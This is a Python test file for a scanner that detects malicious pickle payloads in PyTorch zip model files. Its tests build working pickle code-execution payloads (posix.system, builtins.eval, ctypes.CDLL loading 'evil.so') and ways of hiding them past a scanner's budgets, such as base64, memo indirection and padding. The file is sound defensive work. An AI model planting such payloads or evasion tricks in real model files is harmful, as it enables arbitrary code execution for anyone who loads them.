    storage_blob = b"S'os.\\\\\\nsystem'\n."
    storage_blob += b" " * (-len(storage_blob) % 4)
    _write_referenced_float_storage(model_path, storage_blob)

    result = PyTorchZipScanner(config={"pickle_max_memory_read": 1}).scan(str(model_path))

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "suspicious"
    assert any(
        issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_filters_spooled_line_continuation_passive_url() -> None:
    assert not PyTorchZipScanner._complete_pickle_literal_member_has_line_continuation_suspicious_text(
        b"S'https://docs.example.invalid/os.\\\\\\nsystem(command)'\n."
    )
    assert PyTorchZipScanner._complete_pickle_literal_member_has_line_continuation_suspicious_text(
        b"S'os.\\\\\\nsystem'\n."
    )


def test_pytorch_zip_discovery_bounds_spooled_literal_preservation_reads() -> None:
    reads: list[int] = []

    class RecordingStream(tempfile.SpooledTemporaryFile[bytes]):
        def read(self, size: int = -1) -> bytes:
            reads.append(size)
            return super().read(size)

    literal_size = pytorch_zip_scanner_module._PICKLE_LITERAL_PRESERVATION_STREAM_PROBE_BYTES + 128
    stream = RecordingStream(max_size=1)
    stream.write(b"B" + literal_size.to_bytes(4, "little") + (b"A" * literal_size) + b".")
    stream.seek(0)

    with pytest.raises(pytorch_zip_scanner_module._PickleLiteralPreservationBudgetExceeded):
        PyTorchZipScanner._complete_pickle_literal_stream_has_line_continuation_suspicious_text(
            stream,
            1 + 4 + literal_size + 1,
        )
    assert max(size for size in reads if size >= 0) <= (
        pytorch_zip_scanner_module._PICKLE_LITERAL_PRESERVATION_STREAM_PROBE_BYTES
    )


def test_pytorch_zip_discovery_preserves_spooled_literal_after_trusted_id_downgrade(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_spooled_data_pkl_trusted_id_then_suspicious_literal.pt"
    storage_blob = b"\x00" * 16
    data_pkl = _float_storage_persistent_id_payload_for_bytes("0", storage_blob)
    data_pkl += b"S'os.\\\\\\nsystem'\n."
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl)
        zip_file.writestr("archive/data/0", storage_blob)

    result = PyTorchZipScanner(config={"pickle_max_memory_read": 1}).scan(str(model_path))

    assert "archive/data.pkl" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "suspicious"
    assert any(
        issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
        and issue.details.get("pickle_filename") == "archive/data.pkl"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_continues_literal_inspection_after_surrogate_unicode(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_surrogate_unicode_suspicious_string.pt"
    storage_blob = b"V\\ud800\nS'os.system'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.success is False
    assert result.metadata["pickle_verdict"] == "unknown"
    assert "pickle_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("source") == "bounded_raw_pickle_window"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_scalar_literal_with_magic_method_suspicious_string(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_literal_magic_method_suspicious_string.pt"
    storage_blob = b"S'__reduce__'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "suspicious"
    assert any(
        issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
        and issue.details.get("pickle_filename") == "archive/data/0"
        and issue.details.get("pattern") == "magic method"
        for issue in result.issues
    )


@pytest.mark.parametrize(
    "literal_value",
    [
        b"__del__",
        b"from os import *",
        b"from subprocess import (Popen, run)",
        b'subprocess.\\\nrun("id")',
        b"A" * 32 + b"os . system ('id')",
    ],
)
def test_pytorch_zip_discovery_routes_storage_literals_matching_native_suspicious_strings(
    tmp_path: Path,
    literal_value: bytes,
) -> None:
    model_path = tmp_path / "referenced_storage_native_suspicious_literal.pt"
    storage_blob = _proto0_string_literal(literal_value)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "suspicious"
    assert any(
        issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


@pytest.mark.parametrize("literal", [b"__new__", base64.b64encode(b"__class__"), binascii.hexlify(b"__getinitargs__")])
def test_pytorch_zip_discovery_applies_modelaudit_literal_policy(tmp_path: Path, literal: bytes) -> None:
    path = tmp_path / "storage.pt"
    result = _scan_referenced_float_storage(path, _proto0_string_literal(literal), pad_with=b" ")
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]

    standalone = picklescan_api.scan_file(path)
    assert standalone.metadata["pickle_files"] == ("archive/data.pkl",)
    assert standalone.verdict.value == "clean"


def test_pytorch_zip_discovery_scans_initial_scalar_literal_split_at_probe_boundary(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_initial_scalar_literal_split_nested_pickle.pt"
    nested_payload = b"cposix\nsystem\n(S'echo hidden'\ntR."
    storage_prefix = b"S'" + (b"A" * (pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES - len(b"S'")))
    assert len(storage_prefix) == pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES
    storage_blob = storage_prefix + base64.b64encode(nested_payload) + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_frame_first_scalar_literal_with_encoded_nested_pickle(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_frame_first_scalar_literal_nested_pickle.pt"
    nested_payload = base64.b64encode(b"cposix\nsystem\n(S'echo hidden'\ntR.")
    frame_payload = b"\x8c" + bytes([len(nested_payload)]) + nested_payload + b"."
    storage_blob = b"\x95" + len(frame_payload).to_bytes(8, "little") + frame_payload
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_headerless_binary_nested_pickle_literal(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_headerless_binary_literal_nested_pickle.pt"
    nested_payload = base64.b64encode(b"\x8c\x02os\x8c\x06system\x93)R.")
    storage_blob = b"S'" + nested_payload + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_skips_headerless_binary_literal_near_match(tmp_path: Path) -> None:
    _assert_binary_literal_near_match(
        tmp_path, ("referenced_headerless_binary_literal_near_match.pt"), (b"S'\x8c\x02ok\x94.'\n.")
    )


def test_pytorch_zip_discovery_skips_binary_candidate_budget_noise_near_match(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_binary_candidate_budget_noise_near_match.pt"
    storage_blob = b"S'" + (b"\x8c" * 65) + (b"\xff" * 16) + b"'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert not any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_skips_repeated_text_candidate_budget_near_match(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_repeated_text_candidate_budget_near_match.pt"
    literal = b"abc" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    storage_blob = _proto0_string_literal(literal)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_routes_binary_pickle_after_raw_candidate_budget_gap(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_binary_pickle_after_raw_candidate_budget_gap.pt"
    nested_pickle = b"\x80\x04cbuiltins\neval\n(S'1+1'\ntR."
    literal = (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + b"ZZZZ" + nested_pickle
    storage_blob = _proto0_string_literal(literal)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_routes_binary_pickle_after_long_raw_candidate_budget_gap(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_binary_pickle_after_long_raw_candidate_budget_gap.pt"
    nested_pickle = b"\x80\x04\x8c\x08builtins\x94\x8c\x04eval\x94\x93\x8c\x031+1\x94\x85R."
    literal = (
        (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + (b"!" * 9_000) + nested_pickle
    )
    storage_blob = _proto0_string_literal(literal)
    _assert_referenced_storage_critical(model_path, storage_blob)


@pytest.mark.parametrize("padding_pairs", [8224, 35000])
@pytest.mark.parametrize("has_global", [False, True])
def test_pytorch_zip_discovery_tracks_memos_defined_after_candidate_exhaustion(
    tmp_path: Path, padding_pairs: int, has_global: bool
) -> None:
    literal = (
        b"!"
        + b"U\x000" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
        + b"S'os'\np0\nS'system'\np1\n"
        + b"N0" * padding_pairs
        + b"g0\ng1\n"
        + (b"\x93." if has_global else b"\x86.")
    )
    storage_blob = b"X\xff\xff\xff\xff" + literal

    result = _scan_referenced_float_storage_blob(tmp_path, "post_budget_memo_definitions.pt", storage_blob)

    assert result.success is not has_global
    if has_global:
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
        assert any(
            check.name == "Pickle Discovery"
            and check.details.get("analysis_incomplete") is True
            and "archive/data/0" in check.details.get("zip_entries", [])
            for check in result.checks
        )
    else:
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert result.metadata.get("pickle_verdict") == "clean"


_SYSTEM_CALL_MEMOS = b"\x8c\x02osq\x00\x8c\x06systemq\x01\x8c\x04trueq\x02"
_POPPED_SYSTEM_CALL_MEMOS = b"\x8c\x02osq\x000\x8c\x06systemq\x010\x8c\x04trueq\x020"


def _scan_memo_literal_after_gap(
    tmp_path: Path,
    memo_prefix: bytes,
    *,
    padding_size: int = 9_000,
    suffix: bytes = b"h\x00h\x01\x93h\x02\x85R.",
) -> ScanResult:
    literal = _candidate_gap_prefix(memo_prefix, padding_size=padding_size) + suffix
    return _scan_referenced_float_storage_blob(tmp_path, "storage.pt", _proto0_string_literal(literal))


def test_pytorch_zip_discovery_fails_closed_for_post_budget_stack_global_with_prior_memo_context(
    tmp_path: Path,
) -> None:
    result = _scan_memo_literal_after_gap(tmp_path, _SYSTEM_CALL_MEMOS)

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.details.get("analysis_incomplete") is True and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_fails_closed_for_later_window_stack_global_with_prior_memo_context(
    tmp_path: Path,
) -> None:
    result = _scan_memo_literal_after_gap(tmp_path, _POPPED_SYSTEM_CALL_MEMOS, padding_size=118 * 1024)

    _assert_incomplete_storage_discovery(result)


def test_pytorch_zip_discovery_fails_closed_for_prior_memo_execution_spanning_candidate_cap(
    tmp_path: Path,
) -> None:
    neutral_padding = b"(1" * 5000
    suffix = neutral_padding.join((b"h\x00", b"h\x01", b"\x93h\x02", b"\x85R."))
    result = _scan_memo_literal_after_gap(tmp_path, _SYSTEM_CALL_MEMOS, suffix=suffix)

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_skips_prior_memo_span_without_stack_dependent_opcode(
    tmp_path: Path,
) -> None:
    neutral_padding = b"(1" * 5000
    suffix = neutral_padding.join((b"h\x00", b"h\x01", b"h\x02", b"."))
    result = _scan_memo_literal_after_gap(tmp_path, _SYSTEM_CALL_MEMOS, suffix=suffix)

    assert result.success is True
    assert result.metadata.get("pickle_verdict") == "clean"
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(
        check.name == "Pickle Discovery" and "archive/data/0" in check.details.get("zip_entries", [])
        for check in result.checks
    )


def test_pytorch_zip_discovery_fails_closed_for_prior_memo_beyond_later_window_lookback(
    tmp_path: Path,
) -> None:
    prefix = _SYSTEM_CALL_MEMOS + b"!" * (70 * 1024)
    result = _scan_memo_literal_after_gap(tmp_path, prefix, padding_size=70 * 1024)

    _assert_incomplete_storage_discovery(result)


def test_pytorch_zip_discovery_tracks_memoize_keys_after_explicit_memos(
    tmp_path: Path,
) -> None:
    explicit_memos = b"".join(b"\x8c\x01xq" + bytes([index]) for index in range(10))
    memoized_callable = b"\x8c\x02os\x94\x8c\x06system\x94\x8c\x04true\x94"
    prefix = _IMPOSSIBLE_BINUNICODE_PREFIX + explicit_memos + memoized_callable
    storage = _candidate_gap_prefix(prefix, padding_size=9_000) + b"h\x0ah\x0b\x93h\x0c\x85R."
    result = _scan_referenced_float_storage(tmp_path / "storage.pt", storage, pad_with=b"!")

    _assert_incomplete_storage_discovery(result)


def test_pytorch_zip_discovery_fails_closed_for_impossible_prefix_prior_memo_with_zero_padded_get(
    tmp_path: Path,
) -> None:
    prefix = _IMPOSSIBLE_BINUNICODE_PREFIX + b"!" + _POPPED_SYSTEM_CALL_MEMOS
    storage = _candidate_gap_prefix(prefix) + b"g00\ng01\n\x93g02\n\x85R."
    result = _scan_referenced_float_storage_blob(tmp_path, "storage.pt", storage)

    _assert_incomplete_storage_discovery(result)


def test_pytorch_zip_discovery_skips_post_budget_stack_global_without_prior_memo_context(
    tmp_path: Path,
) -> None:
    result = _scan_memo_literal_after_gap(tmp_path, b"!" * len(_SYSTEM_CALL_MEMOS))

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


@pytest.mark.parametrize("marker", [b"!q", b"!!"], ids=["raw-memo", "same-size-control"])
def test_pytorch_zip_discovery_skips_raw_memo_byte_without_coherent_prior_memo(tmp_path: Path, marker: bytes) -> None:
    storage = _candidate_gap_prefix(_IMPOSSIBLE_BINUNICODE_PREFIX + marker, padding_size=9_000) + b"h\x00R."
    result = _scan_referenced_float_storage(tmp_path / "storage.pt", storage, pad_with=b"!")
    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_routes_global_after_malformed_global_candidate(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_global_after_malformed_global_candidate.pt"
    literal = (
        (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 6))
        + b"foo\nbad! "
        + b"cctypes\nCDLL\n(S'evil.so'\ntR."
    )
    storage_blob = _proto0_string_literal(literal)
    _assert_referenced_storage_critical(model_path, storage_blob)


@pytest.mark.parametrize("has_global", [False, True], ids=["tuple", "stack-global"])
def test_pytorch_zip_discovery_preserves_post_budget_string_operands(tmp_path: Path, has_global: bool) -> None:
    value = b"c\xff" * 65 + b"S'os'\nS'system'\n" + (b"\x93." if has_global else b"\x86.")
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is has_global

    result = _scan_referenced_float_storage_blob(tmp_path, "post-budget-strings.pt", b"X\xff\xff\xff\x7f" + value)

    assert result.success is (not has_global)
    assert ("pytorch_zip_pickle_discovery_incomplete" in result.metadata.get("scan_outcome_reasons", [])) is has_global
    assert should_cache_scan_result(result.to_dict(include_private_metadata=True)) is (not has_global)


@pytest.mark.parametrize("number", [b"inf", b"-inf", b"Infinity", b"nan", b"1.25", b" .5e+2\t", b"1_0.0"])
@pytest.mark.parametrize("has_global", [False, True], ids=["benign-float", "following-global"])
def test_pytorch_zip_discovery_preserves_float_operands_after_candidate_budget(
    tmp_path: Path, number: bytes, has_global: bool
) -> None:
    value = b"c!" * 65 + b"(F" + number + b"\n1" + (b"cos\nsystem\n." if has_global else b"N.")
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is has_global

    result = _scan_referenced_float_storage_blob(tmp_path, "post-budget-float.pt", b"X\xff\xff\xff\x7f" + value)

    assert result.success is (not has_global)
    assert ("pytorch_zip_pickle_discovery_incomplete" in result.metadata.get("scan_outcome_reasons", [])) is has_global
    if not has_global:
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert result.metadata["pickle_verdict"] == "clean"
    assert should_cache_scan_result(result.to_dict(include_private_metadata=True)) is (not has_global)


@pytest.mark.parametrize(
    "tail",
    [b"F!" + b"!" * 70000, b"F" * 70000, b"F1" + b"1" * 70000],
    ids=["invalid-number", "repeated-markers", "unterminated-number"],
)
def test_pytorch_zip_float_operand_recovery_preserves_unrelated_storage_bytes(tmp_path: Path, tail: bytes) -> None:
    value = b"c\xff" * 65 + tail
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False

    result = _scan_referenced_float_storage_blob(tmp_path, "float-prefix-near-match.pt", b"X\xff\xff\xff\x7f" + value)

    assert result.success is True
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert result.metadata["pickle_verdict"] == "clean"


@pytest.mark.parametrize("size", [65536, 1048000])
def test_pytorch_zip_malformed_global_recovery_shares_work_budget(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, size: int
) -> None:
    value = b"c\xff" * 65 + b"c\x80" * (size // 2)
    calls = 0
    original = PyTorchZipScanner._raw_nested_punctuation_name_operand_end

    def counted_name_end(*args: Any, **kwargs: Any) -> int:
        nonlocal calls
        calls += 1
        return original(*args, **kwargs)

    monkeypatch.setattr(PyTorchZipScanner, "_raw_nested_punctuation_name_operand_end", staticmethod(counted_name_end))
    remaining = [65536]
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining)
    assert remaining == [-1]
    assert calls <= 65537

    result = _scan_referenced_float_storage_blob(tmp_path, "malformed-global-work.pt", b"X\xff\xff\xff\x7f" + value)

    assert result.success is False
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert should_cache_scan_result(result.to_dict(include_private_metadata=True)) is False


def test_pytorch_zip_discovery_preserves_embedded_bytes_in_mixed_unicode_literal(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_mixed_unicode_embedded_bytes.pt"
    nested_pickle = b"\x80\x04\x8c\x02os\x94\x8c\x06system\x94\x93\x8c\x04true\x94\x85R."
    storage_blob = pickle.dumps("\u2603" + nested_pickle.decode("latin-1"), protocol=0)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_routes_later_binary_pickle_after_benign_binary_decoy(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_later_binary_pickle_after_benign_binary_decoy.pt"
    benign_decoy = pickle.dumps(None, protocol=4)
    nested_pickle = b"\x80\x04\x8c\x08builtins\x94\x8c\x04eval\x94\x93\x8c\x031+1\x94\x85R."
    literal = (
        b"N."
        + (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 6))
        + benign_decoy
        + b"!"
        + nested_pickle
    )
    storage_blob = _proto0_string_literal(literal)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_routes_headerless_binary_pickle_after_budget_noise(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_headerless_binary_pickle_after_budget_noise.pt"
    nested_pickle = b"\x8c\x02os\x8c\x06system\x93)R."
    literal = (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + (b"!" * 100) + nested_pickle
    storage_blob = _proto0_string_literal(literal)
    _assert_referenced_storage_critical(model_path, storage_blob)


def _budget_exhausted_headerless_extension_literal() -> bytes:
    payload = b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    return b"C" + bytes([len(payload)]) + payload + b"0\x82\x01"


def _budget_exhausted_truncated_inst_literal() -> bytes:
    padding = b"c" * pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    return padding + b"iposix\nsystem\n"


@pytest.mark.parametrize(
    ("literal", "case_name"),
    [
        (_budget_exhausted_headerless_extension_literal(), "extension_after_headerless_literal_budget"),
        (_budget_exhausted_truncated_inst_literal(), "inst_after_candidate_budget"),
    ],
)
def test_pytorch_zip_discovery_routes_budget_exhausted_storage(
    tmp_path: Path,
    literal: bytes,
    case_name: str,
) -> None:
    model_path = tmp_path / f"referenced_{case_name}.pt"
    storage_blob = _proto0_string_literal(literal)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]


def test_pytorch_zip_discovery_routes_bytearray8_literal_after_trivial_prefix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_bytearray8_after_trivial_prefix.pt"
    encoded = base64.b64encode(b"cposix\nsystem\n)R.")
    storage_blob = b"N.\x96" + len(encoded).to_bytes(8, "little") + encoded + b"."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_routes_extension_opcode_after_raw_candidate_budget_gap(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_extension_opcode_after_raw_candidate_budget_gap.pt"
    literal = (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + (b"A" * 10) + b"\x82\x01."
    storage_blob = _proto0_string_literal(literal)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        check.details.get("pickle_rule_code") == "EXTENSION_REF"
        and check.details.get("pickle_filename") == "archive/data/0"
        for check in result.checks
    ) or any(
        issue.details.get("pickle_rule_code") == "EXTENSION_REF"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_skips_stack_global_without_operands_near_match(tmp_path: Path) -> None:
    _assert_binary_literal_near_match(
        tmp_path, ("referenced_stack_global_without_operands_near_match.pt"), (b"N.\x93.\x00\x00")
    )


def test_pytorch_zip_discovery_scans_malformed_separator_before_security_pickle(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_malformed_separator_before_security_pickle.pt"
    storage_blob = b"N.!cposix\nsystem\n(S'echo hidden'\ntR."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_malformed_separator_after_security_opcode_prefix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_malformed_separator_after_security_opcode_prefix.pt"
    storage_blob = b"N.cfoo\nbar\n\xffcposix\nsystem\n(S'echo hidden'\ntR."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_encoded_pickle_after_malformed_separator(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_encoded_pickle_after_malformed_separator.pt"
    nested_payload = base64.b64encode(b"cposix\nsystem\n(S'echo hidden'\ntR.")
    storage_blob = b"N.!S'" + nested_payload + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_encoded_pickle_after_repeated_malformed_separator(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_encoded_pickle_after_repeated_malformed_separator.pt"
    nested_payload = base64.b64encode(b"cposix\nsystem\n(S'echo hidden'\ntR.")
    storage_blob = b"N.ZZS'" + nested_payload + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_encoded_pickle_after_mixed_malformed_separators(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_encoded_pickle_after_mixed_malformed_separators.pt"
    nested_payload = base64.b64encode(b"cposix\nsystem\n(S'echo hidden'\ntR.")
    storage_blob = b"N.#@S'" + nested_payload + b"'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("pickle_filename") == "archive/data/0"
        and issue.details.get("pickle_rule_code") == "DANGEROUS_CALL"
        for issue in result.issues
    )


@pytest.mark.parametrize("separator_count", [9, 16])
def test_pytorch_zip_discovery_scans_encoded_pickle_after_long_malformed_separator(
    tmp_path: Path,
    separator_count: int,
) -> None:
    model_path = tmp_path / "referenced_encoded_pickle_after_long_malformed_separator.pt"
    nested_payload = base64.b64encode(b"cposix\nsystem\n(S'echo hidden'\ntR.")
    storage_blob = b"N." + (b"Z" * separator_count) + b"S'" + nested_payload + b"'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("pickle_filename") == "archive/data/0"
        and issue.details.get("pickle_rule_code") == "DANGEROUS_CALL"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_skips_repeated_malformed_separator_literal_near_match(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_repeated_malformed_separator_literal_near_match.pt"
    storage_blob = b"N." + (b"Z" * 16) + b"S'benign-token'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


@pytest.mark.parametrize(
    "tail",
    [
        b"!\x80\x04N.!" + _malicious_proto0_system_payload(),
        b"!"
        + (b"\x80\x04N." * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1))
        + b"!"
        + _malicious_proto0_system_payload(),
    ],
    ids=["after-benign-binary-candidate", "after-candidate-budget"],
)
def test_pytorch_zip_discovery_scans_malformed_separator_after_benign_binary_candidates(
    tmp_path: Path,
    tail: bytes,
) -> None:
    model_path = tmp_path / "referenced_malformed_separator_after_benign_binary_candidates.pt"
    storage_blob = b"N." + tail
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_reports_large_malformed_separator_tensor_noise_incomplete(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_large_malformed_separator_tensor_noise.pt"
    storage_blob = b"N." + (b"\xff" * 100_000)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert result.metadata.get("pickle_verdict") == "unknown"
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
    assert "pickle_analysis_incomplete" in result.metadata["scan_outcome_reasons"]


def test_pytorch_zip_discovery_routes_binunicode_literal_with_repeated_line_continuations(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_binunicode_repeated_line_continuations.pt"
    storage_blob = b"\x80\x02" + _pickle_binunicode(b"os\\\n\\\n.system('id') ") + b"."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "suspicious"
    assert any(
        issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_skips_malformed_separator_tensor_noise_near_match(tmp_path: Path) -> None:
    _assert_malformed_separator_noise(tmp_path, ("referenced_malformed_separator_tensor_noise.pt"), (100))


def test_pytorch_zip_discovery_skips_large_proto0_global_like_tensor_noise(tmp_path: Path) -> None:
    _assert_malformed_separator_noise(tmp_path, ("referenced_large_proto0_global_like_tensor_noise.pt"), (100_000))


def test_pytorch_zip_discovery_skips_encoded_marker_density_scalar_tensor_noise(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_encoded_marker_density_scalar_tensor_noise.pt"
    storage_blob = _proto0_string_literal(b"a" * 512)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_trailing_candidate_raw_scan_bounds_invalid_marker_attempts(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    original = PyTorchZipScanner._has_security_relevant_pickle_opcode

    counted_has_security_relevant_pickle_opcode = create_autospec(original, side_effect=original)

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_has_security_relevant_pickle_opcode",
        staticmethod(counted_has_security_relevant_pickle_opcode),
    )

    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            b"c" * 100_000,
            sample_is_prefix=False,
        )
        is False
    )
    assert (
        counted_has_security_relevant_pickle_opcode.call_count
        <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    )


def test_pytorch_zip_later_raw_scan_starts_after_scanned_suffix(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls: list[bytes] = []
    long_probe_bytes = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
